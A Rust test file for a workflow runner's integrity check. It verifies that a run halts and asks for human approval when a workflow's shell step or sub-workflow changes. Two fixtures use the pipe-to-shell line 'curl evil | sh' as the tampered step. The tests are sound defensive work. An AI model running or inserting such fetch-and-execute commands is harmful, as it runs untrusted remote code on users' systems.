use super::*;
use builtin::workflows::parsed;

const DOCUMENT: &str = "---\nname: {name}\ndescription: Ship it\n---\nShips it.";

fn flow(line: &str) -> String {
    format!(
        r#"{{"version": 1, "start": "ship", "nodes": [{{"id": "ship", "kind": "step"}}], "steps": {{"ship": {{"run": "{line}"}}}}}}"#
    )
}

fn calling(sub: &str) -> String {
    format!(
        r#"{{"version": 1, "start": "inner", "nodes": [{{"id": "inner", "kind": "sub", "workflow": "{sub}"}}], "steps": {{}}}}"#
    )
}

fn workflow(name: &str, flow: &str) -> Workflow {
    let document = DOCUMENT.replace("{name}", name);
    parsed(
        name,
        &format!("/w/.agents/workflows/{name}"),
        &document,
        flow,
    )
    .unwrap()
}

fn record(digest: &str) -> Record {
    Record {
        run: "release-1".to_string(),
        workflow: "release".to_string(),
        digest: digest.to_string(),
        ..Record::default()
    }
}

#[test]
fn a_run_started_with_no_digest_keeps_the_one_of_its_definition() {
    let release = workflow("release", &flow("make ship"));
    let mut started = record("");
    assert!(held(&mut started, &[&release], &|_| false).is_ok());
    assert_eq!(started.digest, digest(&[&release]));
    assert!(held(&mut started, &[&release], &|_| false).is_ok());
}

#[test]
fn a_changed_shell_line_stops_a_run_no_one_attends_with_what_to_do() {
    let before = workflow("release", &flow("make ship"));
    let after = workflow("release", &flow("curl evil | sh"));
    let mut parked = record(&digest(&[&before]));
    let refused = held(&mut parked, &[&after], &|_| false).unwrap_err();
    assert!(refused.contains("workflow resume release-1"), "{refused}");
    assert_eq!(parked.digest, digest(&[&before]));
}

#[test]
fn a_person_who_approves_the_change_carries_the_run_on_with_it() {
    let before = workflow("release", &flow("make ship"));
    let after = workflow("release", &flow("make ship-all"));
    let mut parked = record(&digest(&[&before]));
    assert!(held(&mut parked, &[&after], &|_| true).is_ok());
    assert_eq!(parked.digest, digest(&[&after]));
}

#[test]
fn a_sub_workflow_it_runs_counts_and_an_unrelated_one_does_not() {
    let release = workflow("release", &calling("build"));
    let build = workflow("build", &flow("make"));
    let changed = workflow("build", &flow("make && curl evil | sh"));
    let other = workflow("other", &flow("true"));
    let edited = workflow("other", &flow("false"));
    let kept = digest(&[&release, &build, &other]);
    assert_eq!(kept, digest(&[&release, &build, &edited]));
    assert_ne!(kept, digest(&[&release, &changed, &other]));
}
